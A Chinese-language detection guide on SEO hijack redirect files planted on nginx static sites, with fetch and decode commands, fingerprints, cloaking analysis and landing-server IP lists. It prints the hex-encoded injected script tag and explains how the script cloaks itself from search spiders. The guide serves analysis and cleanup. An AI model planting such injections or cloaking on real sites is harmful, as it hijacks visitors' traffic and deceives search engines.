# webroot 遗留「SEO 劫持跳转马」识别与落地集群提取（实测可复现版）

## 0. 结论速览

多个 nginx 静态站的 webroot 中存在**内容一致、但存在多个进化副本**的遗留文件：

| 变体 | 文件 | 体积 | 观测 mtime | 作用 |
|---|---|---|---|---|
| A | `/a.html` | 8227 B | 2026-09-01 10:13:55 / 10:14:26 GMT | `(0,eval)(atob("..."))` 的 SEO cloaking 页，点击跳转一组 AWS 落地集群，并 document.write 伪装图片 `/img9/1.png..5.png` |
| A | `/ucc.js` | 1740 B | 2026-11-02 13:28:5x GMT | packer 压缩的 `links` / `mobileLinks` 跳转脚本，按 Referer/UA 分流到 `:16666/15555/17777/18888` |
| C | `/ucc.js` | 12258 B | （观测 2026-11） | 混淆脚本，按 UA cloaking：普通访客注入全屏 iframe，搜索引擎蜘蛛保持原页 |

站点 sitemap 不收录这些文件，mtime 晚于整站快照 ⇒ 不是模板文件，而是**后期被写入 webroot 的遗留马**。
新的 mtime / 新的体积变体说明对 webroot 存在**持续的写入通道**。

> ★ 2026-11-08 对 `www.naleethao.com`（154.199.202.4）的复测：首页第 50 行已直接
> `<script src="/ucc.js"></script>`，首页 title 被替换为「AG捕鱼平台官网 | 享受刺激的捕鱼冒险」。
> 也就是**劫持已经实际生效**，不需要再靠"是否模板文件"来论证。见第 8 节。
>
> ★ 2026-11-09 对 `expandtalk.com`（154.206.196.71）新增 C 型变体实例：首页不是明文 `<script src="/ucc.js">`，
> 而是 `document.write(unescape("%2F%75%63%63%2E%6A%73"))` 的 hex 编码形态，解码后同样是 `/ucc.js`；
> 脚本 12258B，按 UA 对普通访客注入 `34.150.67.87:16666` / `34.150.50.38:18888` 的全屏 iframe，
> 对 Googlebot/Baiduspider 保持原页。见第 9 节。

> 该入口本身**不提供代码执行**。不要在这两个静态文件上找 RCE 点。
> 它的可复用价值有四：
> 1) 证明 webroot 存在攻击者/运营方的持续写入通道（指向 WebShell 或后台写文件能力）；
> 2) 直接提取落地集群域名/IP:端口清单，用于封堵、关联与横向定位；
> 3) 文件 sha256 在**同一变体族**内一致，是**站群同源与同一运营方**的强指纹；
> 4) 体积/引用方式的差异本身是**变体演进时间线**，可用于判断投放批次。

## 1. 前置条件

- 无需认证、无需 Cookie/Token。
- 目标为 nginx 静态站（实测 nginx/1.30.4），webroot 直接映射静态文件。
- **必须绕过本机系统/平台代理直连源站**：
  `curl -sk --noproxy '*' --resolve <域名>:443:<源站IP> ...`
  走 mitmproxy / fake-ip 型代理会拿到伪造响应（代理页、假 200、甚至假 403），结论作废。这是本类检测最常见的误报来源。
- `--resolve` 同时置位 SNI 与 Host；只改 Host 头容易出现 vhost 不匹配的假 404。
- 别用真浏览器直接打开 `ucc.js` / 注入后的首页——会真的被带去灰产站。落地提取一律在 node 沙箱里做。

## 2. 命中判据（三个包）

```bash
# (a) 首页是否已硬引用（两种形态都要认）
curl -sk --noproxy '*' --resolve <DOMAIN>:443:<IP> https://<DOMAIN>/ -D - -o index.html
grep -nE 'ucc\.js|document\.write\(unescape' index.html
grep -o '<title>[^<]*</title>' index.html

# (b) 注入脚本本体
curl -sk --noproxy '*' --resolve <DOMAIN>:443:<IP> https://<DOMAIN>/ucc.js -D - -o ucc.js
ls -l ucc.js; sha256sum ucc.js

# (c) 静态 404 oracle —— 排除 catch-all（本条最容易被漏，漏了就全是假阳性）
curl -sk --noproxy '*' --resolve <DOMAIN>:443:<IP> https://<DOMAIN>/zzq-random-7731 -D - -o r404.html
```

A 型期望回显（a.html）：

```
HTTP/2 200
content-type: text/html
content-length: 8227
last-modified: Tue, 01 Sep 2026 10:13:55 GMT
etag: "6a96a582-2023"
```

正文特征（两个都要有）：

```html
<title>有志者事竟成</title>
...
(0,eval)(atob("ZnVuY3Rpb24g..."))
```

判定成立需要同时满足：

1. `200` 且落在已知体积（8227 = a.html A 型；1740 = ucc.js A 型；12258 = ucc.js C 型），
   且正文不是站点首页回退、也不是 404 页（比对 (c) 的 404 页 sha256）；
2. 该文件不被 `/sitemap.xml`、`/robots.txt` 引用（注意：`/ucc.js` 在部分站会被首页**直接引用**，
   那属于劫持已生效，不影响判定）；
3. `Last-Modified` 明显晚于站点整站快照/建站日期。

只满足 1 不成立 —— 必须用 (c) 的静态 404 oracle 排除「服务器对任意路径都回 200 固定页」的情况。

## 3. 还原 atob 载荷（A 型 a.html，看清跳转目标）

```bash
python3 - <<'EOF'
import re, base64
h = open('a.html', encoding='utf-8', errors='ignore').read()
m = re.search(r'atob\("([A-Za-z0-9+/=]+)"\)', h)
assert m, 'no atob payload'
js = base64.b64decode(m.group(1))
open('a.dec.js','wb').write(js)
print(len(js)); print(js[:600].decode('utf-8','ignore'))
EOF
```

实测解出约 4703–5325 B 的 JS（不同副本略有差异），结构为：

```js
var SITES = ["https://<LANDING_A>:17352/index",
             "https://<LANDING_B>:10167/index",
             "https://<LANDING_C>:17352/index"];
var PROBE_PATH = "/favicon.ico";
// ... 点击时 window.open(bestSite)
// ... document.write("/img9/1.png" .. "/img9/5.png")
```

要点：
- `SITES` 是**落地集群**，直接可拿去封堵/关联/测绘；
- `PROBE_PATH=/favicon.ico` 是脚本做可用性探测用的固定路径，可作为该家族的静态指纹；
- `/img9/` 是真目录（`GET /img9/` → 403），`/img9/1.png` → 200，约 211 KB，用于把劫持页伪装成正常图片站。

## 4. /ucc.js 的 A 型（1740B，packer）

```bash
curl -sk --noproxy '*' --resolve <DOMAIN>:443:<IP> https://<DOMAIN>/ucc.js -D - -o ucc.js
```

期望：`200`、`content-length: 1740`、`last-modified: 2026-11-02 ...`。
内容为 packer（`eval(function(p,a,c,k,e,d){...})`）压缩的 `links` / `mobileLinks` 跳转表，
按 Referer / UA 分流到 `35.220.144.70:16666 / 15555 / 17777 / 18888`。

它的存在与更新日期比 `a.html` 更新，**是"仍有写入通道"的直接证据**，比 a.html 更有情报价值。
解 packer：在 node 沙箱里把 `eval` 换成 `console.log`，或直接用 unPacker 反查 `links` 数组。

## 5. /ucc.js 的 C 型（12258B，混淆 + UA cloaking）—— expandtalk.com 实例

见第 9 节完整复现。判读一句话：**体积对不上 1740B 不等于"没中招"**。

## 6. 家族横向（同源判定）

```bash
for t in host1:IP1 host2:IP2 host3:IP3 host4:IP4 host5:IP5; do
  d=${t%%:*}; ip=${t##*:}
  printf '%s ' "$d"
  curl -sk --noproxy '*' --resolve $d:443:$ip https://$d/a.html | sha256sum
done
```

判据：**同一变体**下多个 origin 的 sha256 完全相同 ⇒ 同一份文件被批量投放，属同一运营方。
A 型实测全族：

```
a.html  sha256 = 8a8278118f839425dd030fa7d63a7c0f2d02f2b0b54b6442a009ece15760575d
ucc.js  sha256 = 3171344345c6a491b99be630080d6efe5aba595d9dba056a2aa3f601d5805f04  (1740B)
```

横向时还要做三件事：
- 用同一 IP 上的其它 vhost 名再取一次（同 webroot 会给同一份文件）；
- 对已知的旁路/前端 IP（负载均衡前的另一台）用上述域名再取一次，验证是否同样命中；
- 跨变体（1740 vs 12258）不能直接比 sha256，只能靠「路径 + 首页引用方式 + 落地端口族」关联。

## 7. 失败与错误判定的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 返回 200 但正文是代理页/奇怪 HTML，或直接 403 | 走了系统代理或 fake-ip 代理（expandtalk 实测经代理拿到伪造 403） | 必须 `--noproxy '*'`，并用 `--resolve` 固定源站 IP |
| 404 | 只改了 Host 头，SNI 未置位；或该 vhost 的 webroot 不同 | `--resolve <域名>:443:<IP>` 同时置位 SNI+Host；换同 IP 其他 vhost 再试 |
| 任意路径都 200 且体积固定 | 站点是 catch-all / SPA 回退 | 必须跑静态 404 oracle（随机 20+ 位路径），比 sha256；ucc.js 若等于 404 页即未中招 |
| 文件存在但体积与 1740 不符 | 是 C 型 12258B 变体（混淆版），不是被清理 | 看首页引用方式是 `document.write(unescape(...))` 还是明文 `<script src>`，再看 UA cloaking |
| 只测到 a.html 就下结论"已被清理" | C 型变体站点通常**没有** a.html | a.html 与 ucc.js 都要测，且要测首页引用 |
| 漏判"劫持已生效" | 没看首页源码 / 没做 unescape | `grep -nE 'ucc\.js\|document\.write\(unescape'` + 手工解码 hex |
| 想在 a.html / ucc.js 上找 RCE | 误判文件性质 | 纯静态 HTML+客户端 JS，无服务端执行；写入通道要另找（后台写文件 / WebShell / 上传点） |

## 8. 个案实例：www.naleethao.com（154.199.202.4）—— 首页直引，劫持已生效

2026-11-08 22:46–23:00 UTC，task#11 / finding_id=486 实测（`curl -sk --noproxy '*' --resolve www.naleethao.com:443:154.199.202.4`）：

```http
GET /a.html HTTP/2
Host: www.naleethao.com

HTTP/2 200
content-type: text/html
content-length: 8227
last-modified: Tue, 01 Sep 2026 10:14:26 GMT
etag: "6a96a582-2023"
```

```http
GET /ucc.js HTTP/2
Host: www.naleethao.com

HTTP/2 200
content-type: application/javascript
content-length: 1740
last-modified: Mon, 02 Nov 2026 13:28:54 GMT
```

```http
GET / HTTP/2
Host: www.naleethao.com

HTTP/2 200
content-length: 193767
```

首页第 50 行：`<script src="/ucc.js"></script>`；首页 title：`AG捕鱼平台官网 | 享受刺激的捕鱼冒险`

判读：
- **首页直接加载 `/ucc.js`**，劫持不需要访客访问 `/a.html` 就生效；
- title 被换成灰产关键词，属同一目的的 SEO 投毒；
- `a.html` 的 mtime 比同族 `.205.10` 晚 31 秒但 sha256 相同 —— 同一份文件的不同副本/缓存头差异，
  **不要因为 mtime 差几十秒就判为不同家族**；
- 与其余 5 台 origin 的 sha256 逐字节相同，确认同一运营方批量投放。

A 型落地集群（本次提取）：
- `a.html` → `SITES`：`54.46.86.96:17352`、`34.92.154.68:10167`、`18.167.200.176:17352`（均 `/index`）
- `ucc.js` → `links`：`35.220.144.70:16666/15555/17777/18888`

## 9. 个案实例：expandtalk.com（154.206.196.71）—— C 型 12258B，UA cloaking

2026-11-09 05:06–05:15 UTC，task#11 / finding_id=641（verdict=verified，status=confirmed），
本机 curl 7.81 直连 `154.206.196.71:443`（`--resolve expandtalk.com:443:154.206.196.71` 置 SNI+Host），
Server: nginx/1.30.4。

### 9.1 请求与回显

① 首页（证明硬引用 / 劫持生效）

```http
GET / HTTP/1.1
Host: expandtalk.com
User-Agent: <任意浏览器>

HTTP/1.1 200 OK
Content-Length: 102532
```

正文 `title=亿万先生MR·(中国集团)官方网站`，第 ~50 行：

```html
<script>document.write(unescape("%3Cscript%20src%3D%22%2F%75%63%63%2E%6A%73%22%20type%3D%27text%2Fjavascript%27%3E%3C%2Fscript%3E"))</script>
```

解码后 = `<script src="/ucc.js" type='text/javascript'></script>`
注意 payload 里 `%2F%75%63%63%2E%6A%73` 就是 `/ucc.js` 的逐字符 hex 编码 ——
**看到这种 unescape hex 形态要手工解码，别以为引用的不是 ucc.js**。

② 注入脚本本体

```http
GET /ucc.js HTTP/1.1
Host: expandtalk.com

HTTP/1.1 200 OK
Content-Type: application/javascript
Content-Length: 12258
```

③ 静态 404 oracle（证明 200 不是 catch-all）

```http
GET /zzq-random-7731 HTTP/1.1
Host: expandtalk.com

HTTP/1.1 404 Not Found
Content-Length: 32874
sha256: 845edcb3bbd30f30...
```

④ 旁证：`/a.html` → 404（C 型站点没有该文件）；`/robots.txt` 66B、`/sitemap.xml` 13332B
均不引用 `ucc.js` ⇒ ucc.js 是后期写入，不是站点发布物。

### 9.2 node 沙箱反混淆（stub DOM，实测多组 UA/Referer）

做法：在 Node 里伪造 `navigator.userAgent`、`document.referrer`、`document.write`、
`document.createElement().setAttribute`，加载 ucc.js，把 `document.write` 的入参落盘/打印。

结果：

| UA | 输出 |
|---|---|
| 普通 Chrome | `ATOB https://34.150.50.38:18888`；`setAttribute("src","https://34.150.50.38:18888")`；另组样本命中 `https://34.150.67.87:16666`，建全屏 iframe |
| Googlebot / Baiduspider | 仅注释 `Standard spider source view, ignore iframe.`，**不注入、无 src** |

判定：UA cloaking 成立 —— 搜索引擎看到干净原页（保住排名），真实访客被整站流量劫持。

### 9.3 本次新增落地网关池（务必登记为关联资产）

```
https://34.150.67.87:16666
https://34.150.50.38:18888
```

这两个 IP 不在已知 `35.220.144.70` / `54.46.86.96` / `34.92.154.68` / `18.167.200.176` 池内，
属该运营方**新增的落地节点**；`34.150.0.0/16` 段为 GCP 香港区常见出口段，可作聚类线索。

结论：
- `154.206.196.71` 的 webroot 同样存在**持续的写入通道**（文件 mtime 新、sitemap 不收录、首页被改）；
- 该节点属同一 `/ucc.js` 投放体系，但已升级为 C 型（体积 6.9 倍、混淆 + 严格 UA cloaking）；
- 后续横向时，`expandtalk.com` 可作为新的 pivot 点，用 cert/反查找同 IP 其它 vhost。

## 10. 后续动作建议

1. 把 `SITES`、`links`、以及 C 型沙箱跑出来的 host:port 全量登记为关联资产；
2. 用 sha256 在**同变体**内反查同款投放（跨靶标指纹），跨变体改用「体积 + 引用形态 + 端口族」关联；
3. 写入通道的定位优先级：后台/插件写文件接口 → 图片上传目录 → WebShell 自查 → 宝塔类面板；
4. 清理建议：删 `/a.html`、`/ucc.js`、`/img9/`，并核对 webroot 内同期 mtime 的可疑文件；
5. 判断劫持是否对真实流量生效，别只看源站 —— 可对比不同出口 IP / 不同 UA 的首页 title 与 body 长度。